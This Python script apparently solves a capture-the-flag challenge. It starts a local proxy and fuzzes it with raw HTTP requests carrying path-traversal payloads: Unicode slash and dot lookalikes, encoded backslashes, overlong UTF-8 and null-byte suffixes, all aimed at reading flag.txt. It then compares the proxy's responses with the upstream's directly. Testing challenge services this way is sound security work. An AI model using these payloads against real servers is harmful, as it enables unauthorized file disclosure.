#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import socket
import subprocess
import time
from pathlib import Path
from urllib.parse import quote


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
OUT = ROOT / "solve" / "attempt-codex-03" / "wsgi_unicode_outputs"
LOG = ROOT / "solve" / "attempt-codex-03" / "wsgi_unicode_paths.log"


def recv_all(host: str, port: int, payload: bytes, timeout: float = 2.0) -> bytes:
    data = bytearray()
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(payload)
        try:
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                data.extend(chunk)
        except socket.timeout:
            pass
    return bytes(data)


def status(resp: bytes) -> str:
    first = resp.split(b"\r\n", 1)[0]
    return first.decode("latin1", "replace")


def body(resp: bytes) -> bytes:
    return resp.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in resp else b""


def raw_get(target: str, host: str = "edge.local") -> bytes:
    return (
        f"GET {target} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "Accept: text/html,application/json,*/*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("latin1")


def pct_utf8(s: str) -> str:
    return quote(s, safe="/.%:_-;")


def variants() -> list[str]:
    seps = [
        "\u2215",  # division slash
        "\u2044",  # fraction slash
        "\uff0f",  # fullwidth slash
        "\u29f8",  # big solidus
        "\u2216",  # set minus
        "\uff3c",  # fullwidth backslash
    ]
    dots = [
        ".",
        "\uff0e",  # fullwidth full stop
        "\u2024",  # one dot leader
        "\u3002",  # ideographic full stop
    ]
    targets: list[str] = []
    bases = ["/flag.txt", "/static/app.css", "/status", "/api/status"]
    for base in bases:
        targets.extend([base, base + ";x=y", base + "/;x=y", base + "%00.css"])
    for sep in seps:
        for dot in dots:
            seqs = [
                f"/static{sep}{dot}{dot}{sep}{dot}{dot}{sep}flag.txt",
                f"/static/{dot}{dot}{sep}{dot}{dot}{sep}flag.txt",
                f"/static{sep}..{sep}..{sep}flag.txt",
                f"/{dot}{dot}{sep}{dot}{dot}{sep}flag.txt",
            ]
            for seq in seqs:
                enc = pct_utf8(seq)
                targets.append(enc)
                targets.append(quote(enc, safe="/%._-;"))
    extras = [
        "/static/%2e%2e%5c%2e%2e%5cflag.txt",
        "/static/%5c..%5c..%5cflag.txt",
        "/static/..%5c..%5cflag.txt",
        "/static/%c1%9c..%c1%9cflag.txt",
        "/static/%e0%80%af..%e0%80%afflag.txt",
        "/static/%2e%2e%ef%bc%8f%2e%2e%ef%bc%8fflag.txt",
        "/static/%2e%2e%e2%88%95%2e%2e%e2%88%95flag.txt",
    ]
    targets.extend(extras)
    return list(dict.fromkeys(targets))


def interesting(resp: bytes) -> bool:
    b = body(resp)
    if re.search(rb"r3ctf|R3CTF|flag|FLAG", b):
        return True
    if not status(resp).startswith(("HTTP/1.1 404", "HTTP/1.0 404")):
        return True
    return False


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    env = os.environ.copy()
    env.setdefault("P1GROXY_LISTEN_PORT", "18080")
    env.setdefault("P1GROXY_UPSTREAM_PORT", "15081")
    proc = subprocess.Popen(
        ["./deploy/run-local.sh"],
        cwd=SRC,
        env=env,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
    )
    try:
        time.sleep(2.0)
        lines = []
        for i, target in enumerate(variants()):
            req = raw_get(target)
            try:
                via_proxy = recv_all("127.0.0.1", 18080, req)
            except Exception as e:
                via_proxy = f"ERROR {e}".encode()
            try:
                direct = recv_all("127.0.0.1", 15081, req)
            except Exception as e:
                direct = f"ERROR {e}".encode()
            sp, sd = status(via_proxy), status(direct)
            bp, bd = body(via_proxy), body(direct)
            marker = ""
            if interesting(via_proxy) or interesting(direct) or sp != sd or bp[:80] != bd[:80]:
                marker = "INTERESTING"
                safe = re.sub(r"[^A-Za-z0-9_.-]+", "_", target)[:120]
                (OUT / f"{i:04d}_{safe}_proxy.bin").write_bytes(via_proxy)
                (OUT / f"{i:04d}_{safe}_direct.bin").write_bytes(direct)
            lines.append(f"{i:04d} {marker:11s} proxy={sp!r} direct={sd!r} target={target}")
        LOG.write_text("\n".join(lines) + "\n")
        print(LOG.read_text())
        return 0
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()


if __name__ == "__main__":
    raise SystemExit(main())
